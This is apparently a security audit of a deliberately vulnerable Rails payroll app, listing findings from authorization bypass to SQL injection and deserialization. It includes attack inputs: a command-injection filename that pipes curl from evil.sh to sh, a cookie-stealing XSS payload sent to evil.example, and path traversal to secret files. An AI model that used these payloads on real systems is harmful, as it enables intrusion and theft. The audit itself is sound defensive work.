
## Dockerfile

### [LOW] Container runs as root (no USER directive)
- **File**: `Dockerfile:1-9`
- **CWE**: CWE-250 (Execution with Unnecessary Privileges)
- **Evidence**:
```
FROM --platform=linux/amd64 ruby:3.4.1
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
RUN mkdir /myapp
WORKDIR /myapp
ADD Gemfile /myapp/Gemfile
ADD Gemfile.lock /myapp/Gemfile.lock
RUN gem install bundler
RUN bundle install
ADD . /myapp
```
- **Explanation**: The Dockerfile never declares a `USER` directive, so the application process runs as `root` inside the container. If the Rails application is compromised (e.g., via RCE through a dependency or a web vulnerability), the attacker gains root privileges within the container, which increases the blast radius — especially if the container is granted additional capabilities, mounts, or runs in a misconfigured runtime. An attacker with root in the container can more easily attempt container escapes or tamper with the filesystem. Fix by creating an unprivileged user (`RUN useradd -m app && chown -R app /myapp` and `USER app`).

## app/controllers/admin_controller.rb

### [CRITICAL] Broken authorization – admin check bypassed via `admin_id=1` parameter
- **File**: `app/controllers/admin_controller.rb`:3
- **CWE**: CWE-862 (Missing Authorization) / CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```ruby
before_action :administrative, if: :admin_param, except: [:get_user]
...
def admin_param
  params[:admin_id] != "1"
end
```
- **Explanation**: The admin authorization filter (`administrative`) is only applied when `params[:admin_id] != "1"`. An attacker simply appends `admin_id=1` to any request to this controller and the authorization check is skipped entirely, granting unauthenticated/unprivileged access to every admin action: `dashboard`, `analytics`, `get_all_users`, `update_user`, and `delete_user`. For example, `POST /admin/update_user?admin_id=1` lets any user modify or escalate any account, and `GET /admin/delete_user?admin_id=1&...` lets any user delete other users. Whether the check runs at all is decided by user-controlled input, which is a textbook broken access control flaw.

### [HIGH] SQL injection via attacker-controlled column names in analytics
- **File**: `app/controllers/admin_controller.rb`:13 (consumed at line 17)
- **CWE**: CWE-89 (SQL Injection)
- **Evidence**:
```ruby
if params[:field].nil?
  fields = "*"
else
  fields = custom_fields.join(",")
end

if params[:ip]
  @analytics = Analytics.hits_by_ip(params[:ip], fields)
```
```ruby
def custom_fields
  params.require(:field).keys
end
```
- **Explanation**: `fields` is built by joining the attacker-supplied hash keys of `params[:field]` and passed into `Analytics.hits_by_ip`, where it is interpolated into the SQL `SELECT` clause. An attacker controls the raw string injected into the query, e.g. `?field[1 FROM analytics; --]=x&ip=127.0.0.1`, enabling arbitrary SQL injection (data exfiltration across tables, or destructive statements depending on the DB adapter). Because the value comes from parameter *keys* rather than values, typical value-sanitization is bypassed.

### [HIGH] Mass assignment allows privilege escalation to admin
- **File**: `app/controllers/admin_controller.rb`:39-45
- **CWE**: CWE-915 (Improperly Controlled Modification of Dynamically-Determined Object Attributes)
- **Evidence**:
```ruby
user_params = params[:user].to_unsafe_h if params[:user].respond_to?(:to_unsafe_h)
user_params ||= params[:user]

# Filter out password fields if blank to avoid validation errors
filtered_params = user_params.reject { |k, v| (k == "password" || k == "password_confirmation") && v.blank? }

user.update(filtered_params)
```
- **Explanation**: `params[:user]` is explicitly unwrapped with `to_unsafe_h` and passed straight to `user.update` with no strong-parameter permit list. Any attribute on the `User` model can be set, including `admin`. Combined with the authorization bypass above (or even by a legitimate low-privileged admin context), an attacker can send `user[admin]=true` to escalate any account to administrator, or change other users' `email`, `password`, etc. The comment in the code even acknowledges the vulnerability, but the unsafe pattern remains.

### [MEDIUM] IDOR – `get_user` exempt from authorization exposes arbitrary user data
- **File**: `app/controllers/admin_controller.rb`:3, 27-31
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```ruby
before_action :administrative, if: :admin_param, except: [:get_user]
...
def get_user
  @user = User.find_by_id(params[:admin_id].to_s)
```
- **Explanation**: `get_user` is excluded from the `administrative` filter for every request, so any authenticated (or possibly unauthenticated, depending on `ApplicationController`) user can fetch the full record of any user by iterating `admin_id` values. The response includes whether the target is an admin (`@admin_select`) and renders the user object, leaking sensitive account information for all users.

## app/controllers/api/v1/mobile_controller.rb

### [CRITICAL] Authentication bypass via skipped authentication filter
- **File**: `app/controllers/api/v1/mobile_controller.rb:3`
- **CWE**: CWE-285 (Improper Authorization) / CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```ruby
skip_before_action :authenticated
```
- **Explanation**: The controller unconditionally skips the global `authenticated` before_action for every endpoint it exposes (`show`, `index`, and any future actions). Any unauthenticated attacker can call these API endpoints without credentials and receive the responses directly. Combined with the unsafe reflection below, this grants unauthenticated access to arbitrary application data.

### [CRITICAL] Unsafe reflection: user-controlled `constantize` allows arbitrary model data exposure
- **File**: `app/controllers/api/v1/mobile_controller.rb:10` (also line 17)
- **CWE**: CWE-470 (Use of Externally-Controlled Input to Select Classes or Code, 'Unsafe Reflection')
- **Evidence**:
```ruby
model = params[:class].classify.constantize
respond_with model.find(params[:id]).to_json
```
- **Explanation**: `params[:class]` is attacker-controlled and passed to `classify.constantize`, instantiating any class in the application by name. An attacker can supply `class=User` (or any other model, e.g. `ApiKey`, `PaymentRecord`) to dump records from any table via `find`/`all`, since there is no allowlist and no authentication on this controller (see the skipped `authenticated` filter). Impact: unauthenticated mass data exfiltration of any ActiveRecord model, including user credentials, tokens, and PII. In the worst case, if a non-model class has sensitive class methods or a dangerous `find`/`all`/`to_json` behavior, it can lead to further abuse. The class name must be restricted to a strict allowlist of intended, authorized models.

### [MEDIUM] Security gate based solely on spoofable User-Agent header
- **File**: `app/controllers/api/v1/mobile_controller.rb:30`
- **CWE**: CWE-290 (Authentication Bypass by Spoofing)
- **Evidence**:
```ruby
request.user_agent =~ /ios|android/i
```
- **Explanation**: The `mobile_request?` gate (used as a `before_action`, so a `false` return halts the request) relies entirely on the client-supplied `User-Agent` header. Any attacker can bypass this check trivially by sending `User-Agent: ios` with curl or any HTTP client, defeating the intended restriction of these endpoints to mobile traffic. Access-control decisions must not be based on client-controlled headers.

## app/controllers/application_controller.rb

### [HIGH] CSRF protection globally disabled (protect_from_forgery commented out)
- **File**: `app/controllers/application_controller.rb:9`
- **CWE**: CWE-352
- **Evidence**:
```
  # Prevent CSRF attacks by raising an exception.
  # For APIs, you may want to use :null_session instead.
  #protect_from_forgery with: :exception
```
- **Explanation**: The only CSRF protection in the base controller is commented out, so **every** state-changing action in the application (inheriting from `ApplicationController`) accepts cross-site forged requests. Since `current_user` authenticates via `cookies[:auth_token]` (a cookie automatically attached by the browser to requests against the app's origin), an attacker can host a page that auto-submits a form to e.g. a fund-transfer, profile-update, or admin action, and the request will execute with the victim's session. Impact: full account-targeted request forgery (unauthorized transfers, privilege changes, data modification) against any authenticated user, including admins.

### [MEDIUM] Sanitization function is a no-op — CSS/style injection (XSS)
- **File**: `app/controllers/application_controller.rb:58-60`
- **CWE**: CWE-79
- **Evidence**:
```
  def sanitize_font(css)
    css
  end
```
- **Explanation**: `sanitize_font` is exposed as a view helper (`helper_method :sanitize_font`) and is evidently intended to sanitize attacker-influenceable CSS before it is rendered (e.g., in user-controlled style attributes or `<style>` blocks). It returns its input completely unmodified. Any view that renders user-supplied CSS through this helper outputs it verbatim, allowing an attacker to inject arbitrary CSS. In style contexts this enables CSS injection/exfiltration (e.g., attribute-value exfiltration via background-image URLs or `url()` payloads) and, depending on the rendering context, can escalate to stored XSS when the value is placed in an HTML attribute without additional escaping. Impact: session/data theft from users viewing attacker-controlled content.

### [LOW] Host header injection into ActionMailer global configuration
- **File**: `app/controllers/application_controller.rb:13-16`
- **CWE**: CWE-640 (improper trust of attacker-controlled Host header)
- **Evidence**:
```
  def mailer_options
    ActionMailer::Base.default_url_options[:protocol] = request.protocol
    ActionMailer::Base.default_url_options[:host]     = request.host_with_port
  end
```
- **Explanation**: The `Host` header of incoming requests is attacker-controlled and is written into the **global** `ActionMailer::Base.default_url_options`, which is used to build URLs in all outbound emails (password resets, notifications, etc.). An attacker who can trigger an email (e.g., a password-reset request) while supplying a malicious `Host` header can poison the reset link to point at a domain they control (`http://evil.com/password_reset?token=...`). If the victim clicks the poisoned link, the reset token is delivered to the attacker, leading to account takeover. It is also a race condition on shared global state in multi-threaded servers. Impact is contingent on emails containing `*_url` links being triggerable by unauthenticated users, hence LOW here.

## app/controllers/benefit_forms_controller.rb

### [CRITICAL] Arbitrary file download via path traversal in `download`
- **File**: `app/controllers/benefit_forms_controller.rb:11-13`
- **CWE**: CWE-22 (Path Traversal) / CWE-23
- **Evidence**:
```ruby
path = params[:name]
file = params[:type].constantize.new(path)
send_file file, disposition: "attachment"
```
- **Explanation**: The `name` parameter is fully attacker-controlled and passed directly as the file path to `send_file` with no sanitization, allow-listing, or restriction to the intended upload directory. An attacker can supply `name=../../config/master.key` (or any path such as `/etc/passwd`, `config/database.yml`, `.env`) to read arbitrary files on the server, including Rails credentials, database secrets, and application source code. The `rescue` only redirects on error, so successful traversal silently returns the file contents.

### [HIGH] Unsafe constantization of user-supplied parameter (arbitrary class instantiation)
- **File**: `app/controllers/benefit_forms_controller.rb:12`
- **CWE**: CWE-470 (Use of Externally-Controlled Input to Select Classes or Code)
- **Evidence**:
```ruby
file = params[:type].constantize.new(path)
```
- **Explanation**: `params[:type]` is passed to `constantize`, allowing the attacker to instantiate any class loadable in the application with an attacker-chosen constructor argument. For example, `type=File&name=/etc/passwd` yields `File.new("/etc/passwd")` which is then handed to `send_file`, but other classes can be instantiated too (e.g., classes whose constructors perform network calls, delete files, or have dangerous side effects). Combined with the path traversal above, this gives full control over which object is constructed and what path is streamed to the client. The `type` value should be validated against an explicit allow-list (e.g., `%w[Benefits]`).

### [MEDIUM] Uploaded files stored in publicly served directory
- **File**: `app/controllers/benefit_forms_controller.rb:70-71`
- **CWE**: CWE-538 (Insertion of Sensitive Information into Externally-Accessible File or Directory)
- **Evidence**:
```ruby
data_path = Rails.root.join("public", "data")
@uploaded_files = Dir.glob("#{data_path}/*")...
```
- **Explanation**: Uploaded benefit forms (PDFs, DOCs, images — likely containing PII such as insurance or payroll documents) are stored under `public/data`, which Rails/web servers serve statically without any authentication or authorization check. Anyone who obtains or guesses a file name (names are enumerated in the index view and are user-controlled via `original_filename`) can download other users' benefit documents directly via `/data/<filename>`, bypassing the controller entirely. Files should be stored outside `public/` and served through an authenticated controller action.

_No other vulnerabilities found._

## app/controllers/password_resets_controller.rb

### [CRITICAL] Insecure deserialization of user-controlled data with `Marshal.load`
- **File**: `app/controllers/password_resets_controller.rb:6`
- **CWE**: CWE-502
- **Evidence**:
```ruby
user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?
```
- **Explanation**: The `params[:user]` value is fully attacker-controlled and passed directly to `Marshal.load`. Ruby's `Marshal` deserialization can be abused to achieve remote code execution: an attacker crafts a Base64-encoded Marshal payload containing a gadget chain (e.g., objects whose `_dump`/`marshal_load` or `method_missing` hooks execute arbitrary code, a well-known technique against Ruby apps). Since this endpoint is reachable without authentication (`skip_before_action :authenticated`), any unauthenticated attacker can send a crafted `user` parameter to `reset_password` and execute arbitrary code on the server.

### [CRITICAL] Predictable password reset token (unsalted MD5 of email + user ID)
- **File**: `app/controllers/password_resets_controller.rb:47-50`
- **CWE**: CWE-640
- **Evidence**:
```ruby
def generate_token(id, email)
  hash = Digest::MD5.hexdigest(email)
  "#{id}-#{hash}"
end
```
- **Explanation**: The reset token is merely the user's ID concatenated with an unsalted MD5 hash of their email address. Both components are guessable: user IDs are sequential/enumerable, and email addresses are commonly known or discoverable. An attacker can compute the valid reset token for any victim offline (e.g., `1-#{MD5("victim@example.com")}`), pass it to `confirm_token` (which validates it successfully), then set a new password via `reset_password`, fully taking over any account without needing access to the victim's email. Tokens should be cryptographically random (e.g., `SecureRandom.hex(32)`), hashed at rest, and time-limited/single-use.

### [HIGH] Reflected XSS via `html_safe` on user-supplied email parameter
- **File**: `app/controllers/password_resets_controller.rb:36`
- **CWE**: CWE-79
- **Evidence**:
```ruby
flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
```
- **Explanation**: The attacker-controlled `params[:email]` is interpolated into the flash message and explicitly marked `html_safe`, bypassing Rails' output encoding. When the flash message is rendered, injected JavaScript executes in the victim's browser. An attacker can send a victim a link such as `/forgot_password?email=<script>...</script>` (or a form auto-submitting to it) to steal sessions or perform actions on behalf of the logged-in user. The `.html_safe` call should be removed so the value is HTML-escaped.

### [LOW] User enumeration via differential responses in forgot-password flow
- **File**: `app/controllers/password_resets_controller.rb:30-37`
- **CWE**: CWE-204
- **Evidence**:
```ruby
if @user && password_reset_mailer(@user)
  flash[:success] = "Password reset email sent to #{params[:email]}"
  redirect_to :login
else
  flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
end
```
- **Explanation**: The response differs depending on whether the submitted email address exists in the database: registered emails receive the success message (and an email), while unknown emails receive an error. An unauthenticated attacker can script requests against this endpoint to enumerate valid user email addresses, which facilitates credential-stuffing and the token-prediction attack described above. The endpoint should return a generic message regardless of account existence.

## app/controllers/pay_controller.rb

### [HIGH] Broken access control (IDOR) in `destroy` – any user can delete any pay record
- **File**: `app/controllers/pay_controller.rb:28-30`
- **CWE**: CWE-639
- **Evidence**:
```ruby
def destroy
  pay = Pay.find_by_id(params[:id])
  if pay.present? and pay.destroy
```
- **Explanation**: The record is looked up solely by the attacker-supplied `params[:id]` and destroyed without verifying that it belongs to `current_user` (no `pay.user_id == current_user.id` check and no scoping such as `current_user.pay.find_by_id`). Any authenticated user can delete another user's direct-deposit/bank record by iterating over IDs, causing data loss and tampering with other users' payroll data.

### [HIGH] Unauthenticated-to-data decryption oracle via `decrypted_bank_acct_num`
- **File**: `app/controllers/pay_controller.rb:38-42`
- **CWE**: CWE-200
- **Evidence**:
```ruby
def decrypted_bank_acct_num
  decrypted = Encryption.decrypt_sensitive_value(params[:value_to_decrypt])
  respond_to do |format|
    format.json { render json: {account_num: decrypted || "No Data" } }
  end
end
```
- **Explanation**: The endpoint decrypts an arbitrary attacker-supplied ciphertext and returns the plaintext, with no authorization check tying the ciphertext to the requesting user's own records. Combined with the fact that bank account numbers are stored encrypted, any user who can obtain (or brute-force/enumerate) another user's stored ciphertext — e.g., via an IDOR in a show/list endpoint or a database leak — can submit it here and recover the plaintext bank account number. This turns the application into a decryption oracle for all "sensitive values" protected by `Encryption`.

### [MEDIUM] Sensitive bank account data returned unmasked in `show`
- **File**: `app/controllers/pay_controller.rb:22-25`
- **CWE**: CWE-359
- **Evidence**:
```ruby
format.json { render json: {user: current_user.pay.as_json} }
```
- **Explanation**: `as_json` serializes the full `Pay` model, including the bank account and routing numbers, with no attribute filtering or masking. If any XSS, logging middleware, proxy, or browser extension captures this JSON response, the full financial account details are exposed; the API also makes bulk exfiltration trivial for an attacker with a session (e.g., via CSRF-driven JSON retrieval or a compromised companion page). Only the last four digits should be exposed here, with the full number retrievable only through the audited decryption flow.

## app/controllers/sessions_controller.rb

### [MEDIUM] Open Redirect via `params[:url]`
- **File**: `app/controllers/sessions_controller.rb:12` (used at line 26)
- **CWE**: CWE-601
- **Evidence**:
```
path = params[:url].present? ? params[:url] : home_dashboard_index_path
...
redirect_to path
```
- **Explanation**: The attacker-controlled `url` parameter is passed directly from the login form (`new` renders it, `create` redirects to it) without validation against the application's host or an allowlist. An attacker can craft a phishing link such as `https://vulnerable-app.com/login?url=https://evil.example.com` (or a protocol-relative `//evil.example.com`, or a `javascript:` URI depending on the Rails version). Because the redirect happens only after the user submits credentials, the victim is more likely to trust the legitimate-looking login page, and after authenticating they are silently forwarded to the attacker's site — a classic phishing/credential-harvesting enabler. The fix is to validate the value with a same-origin check (e.g., `URI.parse(url).host.nil? || URI.parse(url).host == request.host`) or use a route-based allowlist such as `redirect_to path only_path: true` / Rails' `url_from` helper.

## app/controllers/tutorials_controller.rb

### [HIGH] ReDoS via catastrophic regex backtracking in email validation endpoint
- **File**: `app/controllers/tutorials_controller.rb:23`
- **CWE**: CWE-1333 (Inefficient Regular Expression Complexity)
- **Evidence**:
```
  email_pattern = /^([a-zA-Z0-9_\-\.]+)@((\[[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}\.)|(([a-zA-Z0-9\-]+\.)+))([a-zA-Z]{2,4}|[0-9]{1,3})(\]?)$/

  begin
    start_time = Time.now
    is_valid = email =~ email_pattern
```
- **Explanation**: The endpoint applies a regex with nested/overlapping quantifiers (`([a-zA-Z0-9\-]+\.)+` combined with the alternation and trailing groups) to attacker-controlled `params[:email]`. A crafted input such as a long local part followed by many `a.` repetitions and a non-matching tail forces exponential backtracking. Although Rails 8's default `Regexp.timeout = 1` prevents an infinite hang, each request still burns a full second of CPU on a single thread, and the endpoint is explicitly unauthenticated (`skip_before_action :authenticated` on line 4), so an attacker can trivially script many parallel requests to exhaust worker threads/CPUs and deny service to legitimate users. The `Regexp::TimeoutError` rescue only converts the hang into a 1-second CPU stall per request — the DoS amplification remains.

### [HIGH] ReDoS via nested quantifiers `(a+)+` in username validation endpoint
- **File**: `app/controllers/tutorials_controller.rb:57`
- **CWE**: CWE-1333 (Inefficient Regular Expression Complexity)
- **Evidence**:
```
  # EXTREMELY VULNERABLE: Nested quantifiers (a+)+
  # This is the canonical ReDoS example
  username_pattern = /^(a+)+$/

  begin
    start_time = Time.now
    is_valid = username =~ username_pattern
```
- **Explanation**: The pattern `^(a+)+$` is the textbook catastrophic-backtracking regex: any input of many `a` characters followed by a single non-matching character (e.g. `"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaX"`) causes exponential backtracking. Like the email endpoint, this action is reachable without authentication (`skip_before_action :authenticated`), so an attacker can send repeated requests that each consume the full `Regexp.timeout` (1s) of CPU per worker thread, enabling an unauthenticated CPU-exhaustion denial-of-service against the application.

### [LOW] Unauthenticated exposure of tutorial endpoints via authentication skip
- **File**: `app/controllers/tutorials_controller.rb:4`
- **CWE**: CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```
  skip_before_action :has_info
  skip_before_action :authenticated
```
- **Explanation**: `skip_before_action :authenticated` removes the authentication requirement for every action in this controller, including the ReDoS-vulnerable `redos_email` and `redos_username` endpoints. This turns the regex weaknesses above into unauthenticated denial-of-service vectors and exposes the `supply_chain` and `check_dependencies` endpoints (which disclose internal dependency/vulnerability details about the application stack) to anonymous users. If these actions are intended only for demonstration, they should be environment-gated (e.g. disabled outside development) and not bypass global authentication.

## app/controllers/users_controller.rb

### [CRITICAL] SQL Injection in user lookup
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-89
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]
```
- **Explanation**: The `id` parameter is interpolated directly into the SQL WHERE clause. An attacker (authenticated) can submit `params[:user][:id]` such as `x' OR '1'='1` or a UNION/boolean payload to retrieve arbitrary records, bypass the intended lookup, or extract data from the database (e.g., `id = '1' OR 1=1 --`), depending on how the returned user is subsequently used. This is a classic string-built SQL query that must use parameterization (`User.find_by(id: params[:user][:id])`).

### [CRITICAL] Mass assignment allowing privilege escalation on registration
- **File**: `app/controllers/users_controller.rb:50`
- **CWE**: CWE-915
- **Evidence**:
```ruby
def user_params
  params.require(:user).permit!
end
```
- **Explanation**: `permit!` marks every parameter as permitted, so on account creation (`create` action) an attacker can supply arbitrary model attributes, most notably `admin=true` (or any other sensitive flag such as password reset tokens, roles, etc.). A new signup request with `user[admin]=true` grants the attacker an administrative account, leading to full application compromise. Use an explicit allowlist of attributes.

### [CRITICAL] Broken access control (IDOR) — any user can update any account, including promoting to admin
- **File**: `app/controllers/users_controller.rb:29-36`
- **CWE**: CWE-639 / CWE-862
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]

if user
  user.update(user_params_without_password)
```
- **Explanation**: The `update` action never verifies that the target user matches `current_user`. Any authenticated user can pass another user's `id` and modify that account's email, name, or password (lines 33-35 set the password with no re-authentication or ownership check). Combined with the permitted `:admin` attribute in `user_params_without_password`, an attacker can also set `user[admin]=true` on their own or another account, achieving privilege escalation. The action must authorize that `user.id == current_user.id` (or require admin authorization) and must not accept `:admin` from client input.

### [MEDIUM] Client-controlled `admin` attribute permitted in update
- **File**: `app/controllers/users_controller.rb:55`
- **CWE**: CWE-915
- **Evidence**:
```ruby
params.require(:user).permit(:email, :admin, :first_name, :last_name)
```
- **Explanation**: Even outside the IDOR above, `:admin` is an allowlisted attribute in `update`, so any authenticated user can escalate their own privileges by submitting `user[admin]=true` to the update endpoint. Role/authorization flags must never be assignable from user input.

## app/controllers/work_info_controller.rb

### [HIGH] Insecure Direct Object Reference / Broken Access Control on user work info
- **File**: `app/controllers/work_info_controller.rb:4-8`
- **CWE**: CWE-639
- **Evidence**:
```
@user = User.find_by(id: params[:user_id])
if !(@user) || @user.admin
  flash[:error] = "Sorry, no user with that user id exists"
  redirect_to home_dashboard_index_path
end
```
- **Explanation**: The controller fetches any user record based solely on the attacker-controlled `params[:user_id]` without verifying that it matches the currently authenticated user (`current_user`). The only restriction is that the target user must not be an admin. Any authenticated user can enumerate other users' IDs (e.g., `GET /work_info?user_id=42`) and view their work information — a classic IDOR. The impact is unauthorized disclosure of other users' sensitive employment data (salary, SSN, etc., depending on what `index` renders), affecting every non-admin account in the system.

## app/models/benefits.rb

### [HIGH] Path Traversal in uploaded file destination
- **File**: `app/models/benefits.rb:6-7`
- **CWE**: CWE-22
- **Evidence**:
```ruby
full_file_name = "#{data_path}/#{file.original_filename}"
f = File.open(full_file_name, "wb+")
```
- **Explanation**: `file.original_filename` comes from the client-supplied `Content-Disposition` header of an uploaded file and is not sanitized. An attacker can submit a filename such as `../../../lib/tasks/deploy.rake` (or `../../config/initializers/evil.rb`) to write arbitrary files anywhere the application user has permissions, outside the intended `public/data` directory. Since the file contents are also attacker-controlled (`file.read`), this can lead to remote code execution (e.g., overwriting an initializer, cron-driven file, or ERB template). Additionally, files written under `public/` are directly served by the web server, enabling upload of web-accessible malicious content (e.g., HTML for stored XSS).

### [CRITICAL] OS Command Injection via shell-interpolated filename
- **File**: `app/models/benefits.rb:15`
- **CWE**: CWE-78
- **Evidence**:
```ruby
silence_streams(STDERR) { system("cp #{full_file_name} #{data_path}/bak#{Time.zone.now.to_i}_#{file.original_filename}") }
```
- **Explanation**: The attacker-controlled `file.original_filename` is interpolated directly into a string passed to `system`, which spawns a shell. By uploading a file with a crafted filename such as `x; curl http://evil.sh/p.sh | sh; #` (and triggering the save with `backup == "true"`), an attacker executes arbitrary operating-system commands on the server with the privileges of the application process, resulting in full server compromise. The command must be built with an array form (`system("cp", full_file_name, dest)`) or, better, `FileUtils.cp`, and the filename should never be taken raw from the client.

### [MEDIUM] Unsafe use of `RUBY_PLATFORM` constant for OS detection
- **File**: `app/models/benefits.rb:22`
- **CWE**: CWE-1284 (improper input validation leading to platform-dependent behavior) — more precisely this is a correctness trigger for the CWE-78 sink above
- **Evidence**:
```ruby
stream.reopen(RUBY_PLATFORM =~ /mswin/ ? "NUL:" : "/dev/null")
```
- **Explanation**: `RUBY_PLATFORM` is a frozen, deprecated constant that does not reliably reflect the runtime OS (e.g., it is `java` on JRuby and does not match `mswin` on modern Windows Ruby builds that report `x64-mingw-ucrt`). On a Windows host where the match fails, `stream.reopen("/dev/null")` will raise, and the `ensure` block in `silence_streams` may fail to restore `STDERR`, leaving the process with redirected/broken standard streams. More importantly, the fragile platform branching feeds directly into the shell command path (`system`), increasing the likelihood that shell-quoting assumptions are wrong on one platform and enable the command injection described above. This should be replaced with a proper shell-free implementation (`FileUtils.cp`) rather than stream redirection at all.

## app/models/user.rb

### [HIGH] Passwords hashed with unsalted MD5
- **File**: `app/models/user.rb:55` (and `app/models/user.rb:45`)
- **CWE**: CWE-916 (CWE-328 related)
- **Evidence**:
```
def hash_password
  if will_save_change_to_password?
    self.password = Digest::MD5.hexdigest(self.password)
  end
end
```
- **Explanation**: User passwords are stored as unsalted MD5 hex digests. MD5 is cryptographically broken and fast to brute-force; without a salt, attackers who obtain the password hash database (via SQL injection, backup leak, etc.) can recover passwords almost instantly using precomputed rainbow tables or GPU cracking, and identical passwords produce identical hashes. The `authenticate` method at line 45 confirms MD5 is used for login verification. Impact: mass credential compromise, especially given the minimum password length of only 6 characters. Fix: use a modern password-hashing KDF such as bcrypt, Argon2, or PBKDF2 via Rails' built-in `has_secure_password`/`ActiveSupport::Digest` with per-user salts.

### [LOW] Non-constant-time password comparison
- **File**: `app/models/user.rb:45`
- **CWE**: CWE-208
- **Evidence**:
```
if user.password == Digest::MD5.hexdigest(password)
```
- **Explanation**: The password digest is compared with the `==` operator, which short-circuits on the first mismatching byte. A remote timing side channel could in principle be used to incrementally recover a valid digest. While difficult to exploit in practice over a network (and the MD5 storage issue dominates), comparisons of authentication secrets should use a constant-time comparison such as `ActiveSupport::SecurityUtils.secure_compare`.

## app/models/work_info.rb

### [HIGH] Hardcoded cryptographic key used for SSN encryption
- **File**: `app/models/work_info.rb:29-32` (used at lines 15 and 24)
- **CWE**: CWE-321
- **Evidence**:
```ruby
def key
  raise "Key Missing" unless KEY.present?
  KEY
end
```
```ruby
aes.key = key[0..31]
```
- **Explanation**: The encryption key is a global constant `KEY` (a static, hardcoded value shared by the application) rather than a per-record secret derived from a proper key-management scheme. Anyone who obtains the source code, a config dump, or a single leaked copy of `KEY` can decrypt the `encrypted_ssn` column for **every** user in the database. A hardcoded, non-rotatable key also cannot be revoked after a compromise, so a single leak permanently exposes all stored SSNs.

### [MEDIUM] Cleartext storage of sensitive data (SSN) — encryption callback disabled
- **File**: `app/models/work_info.rb:5`
- **CWE**: CWE-312
- **Evidence**:
```ruby
#before_save :encrypt_ssn
```
- **Explanation**: The `before_save :encrypt_ssn` callback is commented out, so the `SSN` attribute is persisted to the database in plaintext; `encrypt_ssn` (which would nil out `SSN` and populate `encrypted_ssn`) never runs. Any database dump, SQL injection elsewhere in the app, backup leak, or log/exception message containing the record exposes users' full Social Security Numbers. The commented-out line and the "We should probably use this" comment indicate the protective control was knowingly disabled.

### [MEDIUM] Unauthenticated AES-CBC encryption (malleable ciphertext / padding oracle risk)
- **File**: `app/models/work_info.rb:39-41` (cipher usage at lines 12-27)
- **CWE**: CWE-327
- **Evidence**:
```ruby
def cipher_type
  "aes-256-cbc"
end
```
- **Explanation**: The SSN is encrypted with AES-256-CBC and no message authentication code (no HMAC/GCM tag is computed or verified on `encrypted_ssn`). CBC ciphertext is malleable: an attacker with write access to the stored ciphertext (e.g., via a SQL injection or compromised DB) can perform bit-flipping on the IV/first block to alter the decrypted SSN without detection, and if the decryption result is ever exposed to the attacker (e.g., through the `last_four` helper returning an error or partial output), CBC padding-oracle decryption of other users' ciphertexts becomes possible. An authenticated mode such as AES-GCM, or an encrypt-then-MAC construction, should be used.

## app/views/layouts/shared/_header.html.erb

### [HIGH] Stored XSS via `html_safe` on user-controlled data
- **File**: `app/views/layouts/shared/_header.html.erb:47`
- **CWE**: CWE-79
- **Evidence**:
```
<span class="text-dark"><%= current_user.first_name.html_safe %></span>
```
- **Explanation**: `current_user.first_name` is user-supplied data (set at registration or via account settings). Calling `.html_safe` bypasses Rails' output escaping, so any HTML/JavaScript stored in the first name is rendered verbatim in every page that includes this header. An attacker can register (or update their profile) with a first name such as `<script>fetch('https://evil.example/?c='+document.cookie)</script>` or an `<img onerror=...>` payload. Since the header renders for the attacker's own session but also for any admin or user who views a page containing that user's identity context, this enables session hijacking, credential theft, and drive-by actions against other users (stored XSS). The comment on lines 41–46 explicitly confirms the developer intentionally bypassed escaping. The fix is to remove `.html_safe` and let ERB escape the value.

## app/views/sessions/new.html.erb

### [HIGH] DOM-based XSS via `location.hash` written with `document.write`
- **File**: `app/views/sessions/new.html.erb:84-89`
- **CWE**: CWE-79
- **Evidence**:
```erb
var hashParam = location.hash.split("#")[1];
if (hashParam) {
  var paramName = hashParam.split('=')[0];
  var paramValue = decodeURIComponent(hashParam.split('=')[1]);
  // VULNERABLE: Directly writing user input to DOM
  document.write("<div class='alert alert-info mt-3'>" + paramValue + "</div>");
}
```
- **Explanation**: The fragment portion of the URL (everything after `#`) is fully attacker-controlled, since fragment values are never sent to the server and thus receive no server-side escaping. The value is decoded with `decodeURIComponent` and concatenated directly into a string passed to `document.write`, so the browser parses it as HTML/JavaScript. An attacker can craft a link such as `https://<host>/login#lang=<img src=x onerror=alert(document.cookie)>` (or any script payload) and send it to a victim. When the victim opens the link, the payload executes in the origin of the application — on the login page this can be used to keylog credentials, steal session cookies/tokens, or rewrite the login form to exfiltrate the victim's username and password to an attacker-controlled endpoint. Because it requires user interaction (clicking a link), it is rated HIGH rather than CRITICAL.

## config/initializers/constants.rb

### [HIGH] Hardcoded cryptographic salt committed to source
- **File**: `config/initializers/constants.rb:2`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-759 (Use of a One-Way Hash without a Salt... applied to fixed secret)
- **Evidence**:
```
ACCESS_TOKEN_SALT = "S4828341189aefiasd#ASDF"
```
- **Explanation**: The salt used to derive access tokens is hardcoded in the repository. Anyone with access to the source code (leaked repo, former employee, public exposure) can reproduce token-derivation offline. If salts are meant to be unique per-user or per-deployment, a global static salt enables precomputed/rainbow-table attacks and token forgery. Secrets like this must be injected via environment variables or a secrets manager and rotated, not committed to source.

### [HIGH] Hardcoded static IV for symmetric encryption
- **File**: `config/initializers/constants.rb:4`
- **CWE**: CWE-329 (Generation of Predictable or Identical IV) / CWE-798
- **Evidence**:
```
RG_IV = "PPKLKAJDKGHALDJL482823458028"
```
